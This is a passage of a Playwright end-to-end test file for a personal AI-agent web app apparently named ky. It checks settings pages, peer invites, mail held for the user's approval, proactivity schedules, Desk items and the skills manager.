    await providers.getByRole("button", { name: "Test and save" }).click();
    await expect(providers.getByRole("listitem").filter({ hasText: "Anthropic" })).toContainText(/\d+ models/);
    await expect(key).toHaveValue("");
    await expect(providers.getByRole("alert")).toBeHidden();
    // Earlier tests leave the main agent picked, not on the default, so pick a Claude model here.
    await settings(page, "Models", "Main agent");
    const claude = panel(page).getByRole("radiogroup", { name: "Main agent model" }).getByRole("radio", { name: /Anthropic/ }).first();
    await claude.click();
    await expect(claude).toHaveAttribute("aria-checked", "true");
    await settings(page, "Models");
    await expect(main).toContainText("Claude");
  } finally {
    await settings(page, "Providers");
    await providers.getByRole("button", { name: "Remove the Anthropic key" }).click();
    await expect(providers.getByRole("listitem").filter({ hasText: "Anthropic" })).toHaveCount(0);
    await settings(page, "Models");
    await expect(main).toContainText("Glm 5.3 Flash");
    await pick(page, "Main agent", /^Glm 5.3 Flash/);
  }
});

test("refuses a Claude subscription token as an Anthropic key, and links to Subscriptions where it goes", async ({ page }) => {
  await open(page);
  await settings(page, "Providers");
  const providers = panel(page).locator(".group").filter({ hasText: "Providers" });

  await providers.getByRole("combobox", { name: "Vendor" }).selectOption({ label: "Anthropic" });
  await providers.getByRole("textbox", { name: "API key", exact: true }).fill("sk-ant-oat01-a-subscription-token");
  await providers.getByRole("button", { name: "Test and save" }).click();
  await expect(providers.getByRole("alert")).toContainText("It goes in Settings › Subscriptions");
  await expect(providers.getByRole("button", { name: "Remove the Anthropic key" })).toBeHidden();

  await providers.getByRole("alert").getByRole("button", { name: "Settings › Subscriptions" }).click();
  await expect(panel(page).getByRole("heading", { name: "Subscriptions" }).first()).toBeInViewport();
});

test("turns Subscriptions off until a machine is paired, and links to Machines", async ({ page }) => {
  // A ky with no paired machine: the server's machine list arrives empty.
  await page.routeWebSocket(/\/agents\/pi-agent\/me/, (socket) => {
    const server = socket.connectToServer();
    socket.onMessage((message) => server.send(message));
    server.onMessage((message) => {
      const frame = decodeServerFrame(String(message));

      socket.send(frame?.type === "tasks" ? JSON.stringify({ ...frame, machines: [] }) : message);
    });
  });
  await open(page);
  await settings(page, "Subscriptions");
  const subscriptions = panel(page).locator("#settings-subscriptions");

  await expect(subscriptions.getByText("Pair a machine first")).toBeVisible();
  await expect(subscriptions.getByRole("textbox", { name: "Claude subscription token" })).toBeDisabled();
  await expect(subscriptions.getByRole("button", { name: "Sign in" })).toBeDisabled();
  await subscriptions.scrollIntoViewIfNeeded();
  await page.screenshot({ path: SHOTS ? `${SHOTS}/6-subscriptions-unpaired.png` : undefined });

  await subscriptions.getByRole("button", { name: "Go to Machines" }).click();
  await expect(panel(page).locator("#settings-machines")).toBeInViewport();
});

test("keeps Subscriptions on while a machine is paired", async ({ page }) => {
  await open(page);
  await settings(page, "Subscriptions");
  const subscriptions = panel(page).locator("#settings-subscriptions");

  await expect(subscriptions.getByRole("textbox", { name: "Claude subscription token" })).toBeEnabled();
  await expect(subscriptions.getByRole("button", { name: "Sign in" })).toBeEnabled();
  await expect(subscriptions.getByText("Pair a machine first")).toHaveCount(0);
  await subscriptions.scrollIntoViewIfNeeded();
  await page.screenshot({ path: SHOTS ? `${SHOTS}/7-subscriptions-paired.png` : undefined });
});

for (const [width, name] of [
  [1280, "panel"],
  [390, "phone"]
] as const) {
  test(`gives the Claude row's note and form room to read at ${name} width`, async ({ page }) => {
    await page.setViewportSize({ width, height: 844 });
    await open(page);
    const show = page.getByRole("button", { name: /Show activity$/ });

    if (await show.isVisible()) await show.click();
    await settings(page, "Subscriptions");
    const subscriptions = panel(page).locator("#settings-subscriptions");
    await subscriptions.scrollIntoViewIfNeeded();
    await subscriptions.screenshot({ path: SHOTS ? `${SHOTS}/claude-row-${name}.png` : undefined });

    const note = await subscriptions.getByText("Paste what claude setup-token prints").boundingBox();
    const input = await subscriptions.getByRole("textbox", { name: "Claude subscription token" }).boundingBox();

    // The note stays on one line, and the input gets a line of its own.
    expect(note?.height).toBeLessThan(20);
    expect(input!.y).toBeGreaterThanOrEqual(note!.y + note!.height);
    expect(input?.width).toBeGreaterThan(160);
    await expect(subscriptions.getByText("Sign in with a code")).toBeVisible();
  });
}

test("switches the theme and keeps it after a reload", async ({ page }) => {
  await open(page);
  await settings(page, "Appearance");
  await panel(page).getByRole("radiogroup", { name: "Theme" }).getByRole("radio", { name: "Dark" }).click();
  await expect(page.locator("html")).toHaveAttribute("data-mode", "dark");

  await page.reload();
  await expect(page.locator("html")).toHaveAttribute("data-mode", "dark");
  await settings(page, "Appearance");
  await panel(page).getByRole("radiogroup", { name: "Theme" }).getByRole("radio", { name: "Light" }).click();
  await expect(page.locator("html")).toHaveAttribute("data-mode", "light");
});

test("picks an accent in Settings › Appearance and keeps it after a reload, Ink taking it off", async ({ page }) => {
  await open(page);
  await settings(page, "Appearance");
  const accents = panel(page).getByRole("radiogroup", { name: "Accent" });
  await expect(accents.getByRole("radio", { name: "Ink", exact: true })).toHaveAttribute("aria-checked", "true");
  await accents.getByRole("radio", { name: "Violet" }).click();
  await expect(accents.getByRole("radio", { name: "Violet" })).toHaveAttribute("aria-checked", "true");
  await expect(page.locator("html")).toHaveAttribute("data-accent", "violet");

  await page.reload();
  await expect(page.locator("html")).toHaveAttribute("data-accent", "violet");
  await settings(page, "Appearance");
  await panel(page).getByRole("radiogroup", { name: "Accent" }).getByRole("radio", { name: "Ink", exact: true }).click();
  await expect(page.locator("html")).not.toHaveAttribute("data-accent", /.*/);
});

test("opens Settings' pages from its first page and comes back with the button or Escape", async ({ page }) => {
  await open(page);
  await settings(page);
  const status = panel(page).getByRole("list", { name: "Status" });
  await expect(status.getByRole("button", { name: /^Main agent/ })).toContainText("Glm 5.3 Flash");

  await status.getByRole("button", { name: /^Main agent/ }).click();
  await expect(panel(page).getByRole("heading", { name: "Main agent" })).toBeFocused();
  await expect(panel(page).getByRole("radiogroup", { name: "Main agent model" })).toBeVisible();

  // Back from a model goes to Models, and focus lands on the row that opened it.
  await page.keyboard.press("Escape");
  await expect(panel(page).getByRole("heading", { name: "Models" }).first()).toBeVisible();
  await expect(panel(page).getByRole("button", { name: /^Main agent/ })).toBeFocused();

  await panel(page).getByRole("button", { name: "Settings", exact: true }).click();
  await expect(status).toBeVisible();
  await expect(panel(page).getByRole("button", { name: /^Models/ })).toBeFocused();
});

test("makes a peer invite in Settings › Peers, and refuses pairing with ky's own address", async ({ page }) => {
  await open(page);
  await settings(page, "Peers");
  await expect(panel(page).getByText("No peers yet")).toBeVisible();

  // One way of adding a peer at a time.
  await expect(panel(page).getByRole("form", { name: "Invite a peer" })).toBeHidden();
  await addFrom(page, "Add a peer", "Invite someone");
  const invite = panel(page).getByRole("form", { name: "Invite a peer" });
  await invite.getByLabel("Name for their ky").fill("Not A Name");
  await invite.getByRole("button", { name: "Make invite" }).click();
  await expect(invite.getByRole("alert")).toContainText("needs a name");

  await invite.getByLabel("Name for their ky").fill("benky");
  await invite.getByRole("button", { name: "Make invite" }).click();
  const origin = new URL(page.url()).origin;
  const line = invite.getByLabel("Invite", { exact: true });
  await expect(line).toHaveText(new RegExp(`^${origin} [0-9a-f]{64}$`));
  await expect(invite.getByText(/It works once, until /)).toBeVisible();
  await expect(invite.getByRole("button", { name: "New invite" })).toBeVisible();
  const sent = (await line.textContent())!;

  await addFrom(page, "Add a peer", "I have an invite");
  await expect(invite).toBeHidden();
  const pair = panel(page).getByRole("form", { name: "Pair with a peer" });
  await expect(pair.getByRole("button", { name: "Pair" })).toBeDisabled();
  // Pasting the invite names the ky after its address.
  await pair.getByLabel("Their invite").fill(sent);
  await expect(pair.getByLabel("Name for their ky")).toHaveValue(new URL(origin).hostname.split(".")[0]!);
  await page.screenshot({ path: SHOTS ? `${SHOTS}/peers-invite.png` : undefined });
  await pair.getByRole("button", { name: "Pair" }).click();
  await expect(pair.getByRole("alert")).toHaveText("That is this ky's own address.");
});

test("tells the chat what a mail to ky says, and sends ky's mail to someone new once the user does in Settings › Mail", async ({ page, request }) => {
  await open(page);
  // The Worker's email handler, as Email Routing calls it.
  const mail = ["From: Ana <ana@friend.test>", "To: ky@mail.test", "Subject: Dinner Friday?", `Message-ID: <${crypto.randomUUID()}@friend.test>`, "", "Are you free?"];
  const delivered = await request.post("/cdn-cgi/handler/email?from=ana@friend.test&to=ky@mail.test", { data: mail.join("\r\n") });
  expect(delivered.ok()).toBe(true);
  // The report comes into the main chat, which answers it (the stack's model echoes).
  await expect(chat(page).getByText('from ana@friend.test, "Dinner Friday?": a summary of a stranger\'s words').first()).toBeVisible();
  await expect(composer(page)).toHaveAttribute("placeholder", "Message ky");

  const to = `desk-${crypto.randomUUID().slice(0, 6)}@cafe.test`;
  await send(page, `tool mail ${JSON.stringify({ action: "send", to, subject: "Table for two", text: "Friday at 7?" })}`);
  await expect(chat(page).getByText(`ky hasn't written to ${to} before`).first()).toBeVisible();

  await settings(page, "Mail");
  await expect(panel(page).getByText("ky@mail.test")).toBeVisible();
  await expect(panel(page).getByText("Friday at 7?")).toBeVisible();
  await page.screenshot({ path: SHOTS ? `${SHOTS}/mail-held.png` : undefined });
  await panel(page).getByRole("button", { name: "Send", exact: true }).click();

  await expect(panel(page).getByText(`To ${to} · Sent`)).toBeVisible();
  await expect(chat(page).getByText(`the user sent your mail to ${to}`).first()).toBeVisible();
  // Sending allowed the address; removing it puts the shared stack back.
  await panel(page).getByRole("button", { name: `Stop allowing ${to}` }).click();
  await expect(panel(page).getByRole("button", { name: `Stop allowing ${to}` })).toBeHidden();
});

test("turns Proactivity off and back on in Settings, the arrow keys moving the choice", async ({ page }) => {
  await open(page);
  await settings(page, "Proactivity");
  const levels = panel(page).getByRole("radiogroup", { name: "Proactivity" });
  const on = levels.getByRole("radio", { name: /^On/ });
  await expect(on).toHaveAttribute("aria-checked", "true");
  // Arrow keys move the choice, as in any radio group.
  await on.focus();
  await page.keyboard.press("ArrowDown");
  await expect(levels.getByRole("radio", { name: /^Off/ })).toHaveAttribute("aria-checked", "true");
  // The choice is kept: a reload still shows it.
  await page.reload();
  await settings(page, "Proactivity");
  await expect(levels.getByRole("radio", { name: /^Off/ })).toHaveAttribute("aria-checked", "true");
  await levels.getByRole("radio", { name: /^Off/ }).focus();
  await page.keyboard.press("ArrowUp");
  await expect(on).toHaveAttribute("aria-checked", "true");
  await expect(on).toBeFocused();
});

test("sets when ky looks over the day in Settings › Proactivity, and hides the times while it is off", async ({ page }) => {
  await open(page);
  await settings(page, "Proactivity");
  const looks = panel(page).locator("#settings-proactivity");
  await expect(looks.getByText("8:00 AM")).toBeVisible();

  await looks.getByRole("button", { name: "Add a time" }).click();
  await looks.getByLabel("Look time").fill("21:15");
  await looks.getByRole("button", { name: "Add", exact: true }).click();
  await looks.getByRole("button", { name: "Remove 8:00 AM" }).click();
  await expect(looks.getByRole("button", { name: "Remove 9:15 PM" })).toBeVisible();
  // Four at most: with four set, there is no time to add.
  await looks.getByRole("button", { name: "Add a time" }).click();
  await looks.getByLabel("Look time").fill("06:45");
  await looks.getByRole("button", { name: "Add", exact: true }).click();
  await expect(looks.getByLabel("Look time")).toBeHidden();
  await expect(looks.getByRole("button", { name: "Add a time" })).toBeHidden();

  // Kept, earliest first: a reload still shows them.
  await page.reload();
  await settings(page, "Proactivity");
  await expect(looks.getByRole("button", { name: /^Remove/ })).toHaveCount(4);
  await expect(looks.getByText(/^\d+:\d\d [AP]M$/)).toHaveText(["6:45 AM", "1:00 PM", "6:00 PM", "9:15 PM"]);

  await panel(page).getByRole("radio", { name: /^Off/ }).click();
  await expect(looks.getByText("9:15 PM")).toBeHidden();
  await panel(page).getByRole("radio", { name: /^On/ }).click();

  // Back to the defaults for the tests after.
  for (const time of ["6:45 AM", "9:15 PM"]) await looks.getByRole("button", { name: `Remove ${time}` }).click();
  await looks.getByRole("button", { name: "Add a time" }).click();
  await looks.getByLabel("Look time").fill("08:00");
  await looks.getByRole("button", { name: "Add", exact: true }).click();
  await expect(looks.getByText(/^\d+:\d\d [AP]M$/)).toHaveText(["8:00 AM", "1:00 PM", "6:00 PM"]);
});

test("sets how many posts a day notify right away in Settings › Proactivity, next to this device's notifications switch", async ({ page }) => {
  await open(page);
  await settings(page, "Proactivity");
  const section = panel(page).locator("#settings-proactivity");
  // This device's switch: the stack's page runs no service worker, so it can't subscribe here.
  await expect(section.getByRole("switch", { name: /Notifications on this device/ })).toBeVisible();
  const rightAway = section.getByLabel(/Per day, at most/);
  await expect(rightAway).toHaveValue("6");

  await rightAway.fill("3");
  await page.reload();
  await settings(page, "Proactivity");
  await expect(rightAway).toHaveValue("3");

  // Back to the default for the tests after.
  await rightAway.fill("6");
  await page.reload();
  await settings(page, "Proactivity");
  await expect(rightAway).toHaveValue("6");
});

test("sets how often ky looks between look times in Settings › Proactivity, and keeps it after a reload", async ({ page }) => {
  await open(page);
  await settings(page, "Proactivity");
  const pace = panel(page).getByRole("radiogroup", { name: "Pace" });
  await expect(pace.getByRole("radio", { name: "Balanced" })).toHaveAttribute("aria-checked", "true");

  await pace.getByRole("radio", { name: "Eager" }).click();
  await expect(panel(page).getByText(/every hour and when mail arrives/)).toBeVisible();
  await page.reload();
  await settings(page, "Proactivity");
  await expect(pace.getByRole("radio", { name: "Eager" })).toHaveAttribute("aria-checked", "true");

  // Back to the default for the tests after.
  await pace.getByRole("radio", { name: "Balanced" }).click();
  await page.reload();
  await settings(page, "Proactivity");
  await expect(pace.getByRole("radio", { name: "Balanced" })).toHaveAttribute("aria-checked", "true");
});

test("shows what the user is working toward on the Desk, with its next step, once ky puts it on the work map", async ({ page }) => {
  await open(page);
  const title = `Launch ${crypto.randomUUID().slice(0, 6)}`;
  await send(page, `tool work_map {"action":"add","title":"${title}","next":"Draft the announcement"}`);
  await expect(chat(page).getByText(new RegExp(`map:\\d+ \\[open\\] ${title}`)).first()).toBeVisible();

  // Activity leaves it to the Desk.
  await panel(page).getByRole("tab", { name: "Activity" }).click();
  await expect(panel(page).getByRole("region", { name: "Today" })).toBeVisible();
  await expect(panel(page).getByText(title)).toHaveCount(0);

  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: /^Desk/ }).click();
  const desk = page.getByRole("region", { name: "Keeping track" });
  const item = desk.getByRole("listitem", { name: title });
  await expect(item).toBeVisible();
  await expect(item.getByText("Next: Draft the announcement")).toBeVisible();

  if (SHOTS) await desk.screenshot({ path: `${SHOTS}/desk.png` });

  // The user clears it, takes that back from the keyboard, and clears it for good: the receipt goes by itself.
  const receipt = desk.getByRole("listitem").filter({ hasText: title });
  await item.getByRole("button", { name: `Clear: ${title}` }).press("Enter");
  await expect(receipt.getByRole("status")).toHaveText("Cleared");
  await expect(receipt.getByRole("button", { name: "Undo" })).toBeFocused();
  await page.keyboard.press("Enter");
  await expect(item.getByText(/^Next: Draft the announcement/)).toBeVisible();
  await item.getByRole("button", { name: `Clear: ${title}` }).click();
  await expect(receipt.getByRole("status")).toHaveText("Cleared");
  await page.mouse.move(0, 0);
  await expect(receipt).toHaveCount(0, { timeout: 10_000 });
  await page.reload();
  await expect(page.getByRole("region", { name: "Desk", exact: true })).toBeVisible();
  await expect(item).toHaveCount(0);
});

test("asks about an item as a story of its own, takes a typed answer or Later, and closes the question with the item", async ({ page }) => {
  await open(page);
  const tag = crypto.randomUUID().slice(0, 6);
  const title = `Interview ${tag}`;

  const track = async (item: string) => {
    await send(page, `tool work_map {"action":"add","title":"${item}","next":"Find out more"}`);
    const listed = chat(page).getByText(new RegExp(`map:\\d+ \\[open\\] ${item}`)).first();
    await expect(listed).toBeVisible();

    return new RegExp(`(map:\\d+) \\[open\\] ${item}`).exec((await listed.textContent()) ?? "")?.[1];
  };

  const ref = await track(title);

  const desk = page.getByRole("region", { name: "Desk", exact: true });
  const nav = page.getByRole("navigation", { name: "Chats" });
  const row = desk.getByRole("listitem", { name: title });
  const stories = desk.getByRole("region", { name: "Briefs" });

  const ask = async (about: string | undefined, question: string) => {
    await page.goto("/");
    const look = { ref: about, needed: "when it is", current: "unknown", action: "brief", kind: "decision", title: question, subtitle: "So I can prepare you", changed: question };
    await send(page, `look> ${JSON.stringify(look)}`);
    await expect(chat(page).getByText(/^echo: look> /).last()).toContainText(question);
    await expect(chat(page).getByText("Working")).toHaveCount(0);
    expect((await page.request.post("/test/look?time=manual")).status()).toBe(204);
    await nav.getByRole("button", { name: /^Desk/ }).click();
    await expect(desk.getByText(question)).toBeVisible();
  };

  // It is asked once, among the stories, and not on the item's row too.
  const first = `When is it, ${tag}?`;
  await ask(ref, first);
  await expect(stories.getByRole("heading", { name: first })).toBeVisible();
  await expect(row).toBeVisible();
  await expect(row.getByText(first)).toHaveCount(0);

  if (SHOTS) await desk.screenshot({ path: `${SHOTS}/desk-question.png` });

  // Later puts it aside, and Undo brings it back.
  await stories.getByRole("button", { name: "Later" }).click();
  const receipt = stories.getByRole("listitem").filter({ hasText: first });
  await expect(receipt.getByRole("status")).toHaveText("Set aside");
  await receipt.getByRole("button", { name: "Undo" }).click();
  await expect(stories.getByRole("heading", { name: first })).toBeVisible();

  // The words go to the chat the brief came from, and the row keeps them.
  await stories.getByRole("textbox", { name: `Your answer: ${first}` }).fill("Thursday at 2");
  await page.keyboard.press("Enter");
  const sent = desk.getByRole("listitem").filter({ hasText: "Sent to ky" });
  await expect(sent).toContainText("Thursday at 2");
  await page.mouse.move(0, 0);
  await expect(row.getByText(/You said: Thursday at 2/)).toBeVisible({ timeout: 10_000 });
  await page.goto("/");
  await expect(chat(page).getByText(`[Desk brief "${first}", about ${ref} "${title}"] Thursday at 2`, { exact: true })).toBeVisible();

  // Clearing an item takes its question with it, and Undo brings both back.
  const trip = `Trip ${tag}`;
  const second = `Who is coming, ${tag}?`;
  const other = desk.getByRole("listitem", { name: trip });
  await ask(await track(trip), second);
  await other.getByRole("button", { name: `Clear: ${trip}` }).click();
  await expect(desk.getByText(second)).toHaveCount(0);
  await desk.getByRole("listitem").filter({ hasText: trip }).getByRole("button", { name: "Undo" }).click();
  await expect(stories.getByRole("heading", { name: second })).toBeVisible();
  await other.getByRole("button", { name: `Clear: ${trip}` }).click();
  await row.getByRole("button", { name: `Clear: ${title}` }).click();
});

test("says on the Desk when ky looks again, and why it booked that look", async ({ page }) => {
  // The booking must land inside the waking window; past 23:30 it falls outside the widest one.
  test.skip(new Date().getHours() === 23 && new Date().getMinutes() >= 30, "too close to midnight for a booking to stay awake");
  await open(page);
  await settings(page, "Proactivity");
  const looks = panel(page).locator("#settings-proactivity");

  const setTimes = async (remove: readonly string[], add: readonly string[]) => {
    for (const time of remove) await looks.getByRole("button", { name: `Remove ${time}` }).click();

    for (const time of add) {
      await looks.getByRole("button", { name: "Add a time" }).click();
      await looks.getByLabel("Look time").fill(time);
      await looks.getByRole("button", { name: "Add", exact: true }).click();
    }
  };

  // A waking window around the whole day, so an hour from now is inside it.
  await setTimes(["8:00 AM", "6:00 PM"], ["00:00", "23:59"]);
  await expect(looks.getByText(/^\d+:\d\d [AP]M$/)).toHaveText(["12:00 AM", "1:00 PM", "11:59 PM"]);
  const why = `The bank said they'd reply ${crypto.randomUUID().slice(0, 4)}`;
  const row = { ref: "next", needed: "the bank's answer", current: "asked them", action: "next", by: new Date(Date.now() + 30 * 60_000).toISOString(), message: why };
  await send(page, `look> ${JSON.stringify(row)}`);
  await expect(chat(page).getByText(/^echo: look> /).last()).toBeVisible();
  await expect(chat(page).getByText("Working")).toHaveCount(0);
  expect((await page.request.post("/test/look?time=13:00")).status()).toBe(204);

  // The Desk reads when the page connects.
  await page.reload();
  await expect(page.getByRole("button", { name: /^ky: Connected/ })).toBeVisible();
  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: /^Desk/ }).click();
  const desk = page.getByRole("region", { name: "Desk", exact: true });
  await expect(desk.getByText(/ky looks again at \d+:\d\d [AP]M/)).toContainText(why);

  if (SHOTS) await desk.screenshot({ path: `${SHOTS}/desk-next.png` });

  // Back to the defaults for the tests after.
  await settings(page, "Proactivity");
  await setTimes(["12:00 AM", "11:59 PM"], ["08:00", "18:00"]);
  await expect(looks.getByText(/^\d+:\d\d [AP]M$/)).toHaveText(["8:00 AM", "1:00 PM", "6:00 PM"]);
});

test("switches to a tapped notification's chat without reloading the page", async ({ page }) => {
  await open(page);
  await page.getByRole("navigation", { name: "Chats" }).getByRole("button", { name: "New side chat" }).click();
  await expect(page).toHaveURL(/\?session=/);
  const side = new URL(page.url()).search;

  // What public/sw.js posts an open ky when a notification is tapped.
  const tap = (search: string) =>
    page.evaluate((query) => navigator.serviceWorker.dispatchEvent(new MessageEvent("message", { data: { type: "open-chat", search: query } })), search);

  // A reload would lose this mark.
  await page.evaluate(() => Object.assign(window, { notReloaded: true }));
  await tap("?session=1");
  await expect(page).toHaveURL(/\/$/);
  await tap(side);
  await expect(page).toHaveURL(new RegExp(`\\${side}$`));
  await expect(page.getByRole("heading", { name: "A side chat" })).toBeVisible();
  expect(await page.evaluate(() => "notReloaded" in window)).toBe(true);
});

test("lists last night's dream in Activity with its reasons, undoes a change, says why another can't be, and pins a skill", async ({ page }) => {
  await signIn(page);
  const tag = crypto.randomUUID().slice(0, 6);
  const [groceries, run] = [`weekly-groceries-${tag}`, `grocery-run-${tag}`];
  const seeded = await page.request.post(`/test/dream-night?tag=${tag}`);
  expect(seeded.ok()).toBe(true);

  await open(page);
  await panel(page).getByRole("tab", { name: "Activity" }).click();
  await panel(page).getByRole("button", { name: /^Earlier/ }).click();
  const night = panel(page).getByRole("region", { name: "Earlier" });
  // Folded, the night is one row of how many changes; it opens in place to each.
  const summary = night.getByRole("button", { name: /^Last night \d+ changes$/ });
  await expect(summary).toHaveAttribute("aria-expanded", "false");
  await summary.click();
  const merge = night.getByRole("listitem", { name: `Merged ${run} into ${groceries}` });
  await expect(merge.getByText(`Same steps as ${groceries}`)).toBeVisible();
  await expect(night.getByRole("listitem", { name: `Edited ${groceries}` }).getByText("You order tea every Friday")).toBeVisible();
  await expect(night.getByRole("listitem", { name: `Made tea-order-${tag}` })).toBeVisible();
  await expect(night.getByText(`“the user drinks green tea, then oolong (${tag})”`)).toBeVisible();
  await night.scrollIntoViewIfNeeded();
  await page.screenshot({ path: SHOTS ? `${SHOTS}/last-night.png` : undefined });

  await merge.getByRole("button", { name: `Undo: Merged ${run} into ${groceries}` }).click();
  await expect(merge.getByText("Undone")).toBeVisible();
  await expect(merge.getByRole("button", { name: /^Undo/ })).toHaveCount(0);

  // The skill changed since the dream edited it, so undoing that edit would lose the newer word: refused, with why.
  await send(page, `tool skill_manage ${JSON.stringify({ action: "patch", name: groceries, old: "Open the list", new: "Open the shared list" })}`);
  await expect(page.getByText(`tool said: Saved patch of ${groceries}`)).toBeVisible();
  const edit = night.getByRole("listitem", { name: `Edited ${groceries}` });
  await edit.getByRole("button", { name: `Undo: Edited ${groceries}` }).click();
  await expect(edit.getByRole("status")).toContainText(`${groceries} changed after this patch`);
  await expect(edit.getByRole("button", { name: `Undo: Edited ${groceries}` })).toBeVisible();
  await page.screenshot({ path: SHOTS ? `${SHOTS}/last-night-undone.png` : undefined });

  // The merged skill is back, as ky wrote it; pinning one keeps after a reload.
  const skills = await skillsPage(page);
  const list = skills.getByRole("navigation", { name: "Skills list" });
  const skillRow = (name: string) => list.getByRole("button", { name: new RegExp(`^${name}`) });
  await expect(skillRow(run)).toBeVisible();
  await skillRow(groceries).click();
  const skill = skills.getByRole("article", { name: groceries });
  await expect(skill.getByText("Skill · Written by ky")).toBeVisible();
  await skill.getByRole("button", { name: "Pin", exact: true }).click();
  await expect(skillRow(groceries).getByRole("img", { name: "Pinned" })).toBeVisible();
  await expect(skill.getByRole("button", { name: "Unpin" })).toHaveAttribute("aria-pressed", "true");
  await expect(skill.getByText("Used 0 times")).toContainText("pinned, so ky's dreams and reviews leave it as it is");
  // The reader settles in with a short transition: shoot it settled.
  await page.evaluate(() => Promise.all(document.getAnimations().map((animation) => animation.finished)));
  await page.screenshot({ path: SHOTS ? `${SHOTS}/skill-pinned.png` : undefined });

  // The page is in the URL, so a reload lands back on it.
  await page.reload();
  await expect(skillRow(groceries).getByRole("img", { name: "Pinned" })).toBeVisible();
});

test("shows a look's post as its own ky message, leaving ky's last answer as it was", async ({ page }) => {
  await open(page);
  const tag = `zq${crypto.randomUUID().slice(0, 6)}`;
  await send(page, `tool memory_note {"text":"${tag}: Kai needs a warm jacket under 10C"}`);
  const saved = chat(page).getByRole("article").filter({ hasText: `${tag}: Kai needs` }).getByText(/^tool said: .*Saved as #\d+/);
  await expect(saved).toBeVisible();
  const id = /#(\d+)/.exec((await saved.textContent()) ?? "")?.[1];
  const said = `Cold this morning (6C): ${tag} Kai needs his warm jacket.`;
  const row = { ref: `memory:${id}`, needed: "Kai's jacket when cold", current: "6C at 08:00", action: "tell", message: said };
  await send(page, `look> ${JSON.stringify(row)}`);
  const answer = chat(page).getByText(/^echo: look> /);
  await expect(answer).toBeVisible();
  await expect(chat(page).getByText("Working")).toHaveCount(0);

  expect((await page.request.post("/test/look?time=08:00")).status()).toBe(204);

  // Its own message, last, as written: the turn before keeps its answer, and no notice wording shows. The thread
  // shows only its latest turns, so the post is counted as the article after the one holding that answer.
  const articles = chat(page).getByRole("article");
  await expect(articles.last()).toHaveText(said);
  await expect(articles.nth(-2).getByText(/^echo: look> /)).toBeVisible();
  await expect(answer).toBeVisible();
  await expect(chat(page).getByText("[ky posted to the user")).toHaveCount(0);
  await page.screenshot({ path: SHOTS ? `${SHOTS}/look-post.png` : undefined, animations: "disabled" });
});

test("shows what ky recalled for a message under it, and the recalled lines on a tap", async ({ page }) => {
  await open(page);
  const tag = `zq${crypto.randomUUID().slice(0, 6)}`;
  await send(page, `tool memory_note {"text":"the user keeps ${tag} tea in the blue tin"}`);
  // Its own turn's answer: older turns fold away as the chat grows, so a count of answers would not hold.
  await expect(chat(page).getByRole("article").filter({ hasText: `${tag} tea in the blue tin` }).getByText(/^tool said: /)).toBeVisible();

  await send(page, `where is my ${tag} tea`);
  await expect(page.getByText(`echo: where is my ${tag} tea`)).toBeVisible();

  // The chip sits under the user's message; the answer and the transcript never hold the block.
  const chip = chat(page).getByRole("button", { name: /^Recalled \d+/ }).last();
  await expect(chip).toBeVisible();
  await expect(chat(page).getByText("<recalled>")).toHaveCount(0);
  await chip.click();
  await expect(chip).toHaveAttribute("aria-expanded", "true");
  await expect(chat(page).getByRole("list", { name: "Recalled context" }).last().getByText(new RegExp(`^memory #\\d+ .*${tag} tea in the blue tin`))).toBeVisible();
  await page.screenshot({ path: SHOTS ? `${SHOTS}/recalled.png` : undefined, animations: "disabled" });
});

test("opens the command palette with the keyboard and runs a command", async ({ page }) => {
  await open(page);
  await page.keyboard.press("ControlOrMeta+k");
  const palette = page.getByRole("dialog", { name: "Commands" });
  await expect(palette).toBeVisible();

  await palette.getByRole("combobox", { name: "Search chats and commands" }).fill("sett");
  await palette.getByRole("option", { name: /Settings/ }).click();
  await expect(palette).toBeHidden();
  await expect(panel(page).getByRole("tab", { name: "Settings" })).toHaveAttribute("aria-selected", "true");
});

test("shows ky's skills, edits one, reverts it and archives it", async ({ page }) => {
  await open(page);
  const name = `web-${crypto.randomUUID().slice(0, 8)}`;
  const create = { action: "create", name, description: "Ordering groceries", body: "Order oat milk." };
  await send(page, `tool skill_manage ${JSON.stringify(create)}`);
  await expect(page.getByText(`tool said: Created ${name}`)).toBeVisible();

  const skills = await skillsPage(page);
  await skills.getByRole("navigation", { name: "Skills list" }).getByRole("button", { name: new RegExp(`^${name}`) }).click();
  const skill = skills.getByRole("article", { name });
  await expect(skill.getByText("Order oat milk.")).toBeVisible();

  await skill.getByRole("button", { name: "Edit" }).click();
  await skill.getByRole("textbox", { name: "Steps" }).fill("Order soy milk.");
  await skill.getByRole("button", { name: "Save" }).click();
  await expect(skill.getByText("Order soy milk.")).toBeVisible();

  await skill.getByRole("button", { name: "History" }).click();
  const versions = skill.getByRole("list", { name: `${name} versions` });
  await expect(versions).toContainText("edit by user");
  await versions.getByRole("button", { name: "Revert" }).click();
  await expect(skill.getByText("Order oat milk.")).toBeVisible();

  await skill.getByRole("button", { name: "Archive" }).click();
  await expect(skill.getByRole("button", { name: "Restore" })).toBeVisible();
});

test("groups a kit with its members as chips, opens a member from one, and shows the kits on the Skills page", async ({ page }) => {
  await open(page);
  const id = crypto.randomUUID().slice(0, 8);
  const [member, kit] = [`web-step-${id}`, `web-kit-${id}`];
  await send(page, `tool skill_manage ${JSON.stringify({ action: "create", name: member, description: "Picks five dinners", body: "## Steps\n1. Pick five dinners." })}`);
  await expect(page.getByText(`tool said: Created ${member}`)).toBeVisible();
  const body = `Run in order.\n\n## Members\n- ${member}\n- gone-${id}`;
  await send(page, `tool skill_manage ${JSON.stringify({ action: "create", name: kit, kind: "kit", description: "Plans the week", body })}`);
  await expect(page.getByText(`tool said: Created ${kit}`)).toBeVisible();

  const skills = await skillsPage(page);
  const list = skills.getByRole("navigation", { name: "Skills list" });
  await list.getByRole("button", { name: new RegExp(`^${kit} Plans`) }).click();
  const chips = skills.getByRole("article", { name: kit }).getByRole("list", { name: `${kit} members` });
  await expect(chips.getByRole("button", { name: `gone-${id}` })).toBeDisabled();
  // A chip opens its member, which says which kit runs it.
  await chips.getByRole("button", { name: member }).click();
  const opened = skills.getByRole("article", { name: member });
  await expect(opened.getByRole("heading", { name: "Steps" })).toBeVisible();
  await expect(opened.getByText(`in ${kit}`)).toBeVisible();

  await skills.getByRole("tab", { name: "Kits" }).click();
  await expect(page).toHaveURL(/skills=kits/);
  await expect(skills.getByRole("button", { name: new RegExp(`^${kit} Plans`) })).toBeVisible();
  await expect(skills.getByRole("button", { name: new RegExp(`^${member} Picks`) })).toBeHidden();
});

test("creates a specialist in the Soul tab, edits its brief and reverts it", async ({ page }) => {
  await open(page);
